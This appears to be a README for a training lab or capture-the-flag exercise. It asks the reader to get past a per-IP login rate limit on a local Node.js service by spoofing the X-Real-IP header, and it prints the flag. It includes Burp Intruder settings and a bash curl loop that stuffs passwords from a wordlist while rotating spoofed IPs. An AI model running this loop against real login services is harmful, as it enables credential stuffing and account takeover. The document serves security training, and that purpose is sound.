# Login Cred Stuffing — Medium (X-Real-IP Bypass)
**Port:** 10002 | **Stack:** Node.js

## Real-World Context
65% of credential stuffing groups (Akamai 2024) use IP header spoofing as their primary bypass.

## Objective
A 5-attempt per-IP rate limit is enforced via `X-Real-IP`. Bypass it.
Flag: `FLAG{cred_stuffing_medium_ok}`

## How to Run
`./run.sh` → port 10002

## Tools
- **Burp Intruder** (Pitchfork) — password in position 1, rotating `X-Real-IP: 10.0.x.1` in position 2

## Curl Hints
```bash
i=1
while read pw; do
  curl -s -X POST http://localhost:10002/login -H "X-Real-IP: 10.0.$i.1" -d "username=admin&password=$pw" | grep -q FLAG && echo "HIT: $pw" && break
  i=$((i+1))
done < ../../wordlists/passwords.txt
```
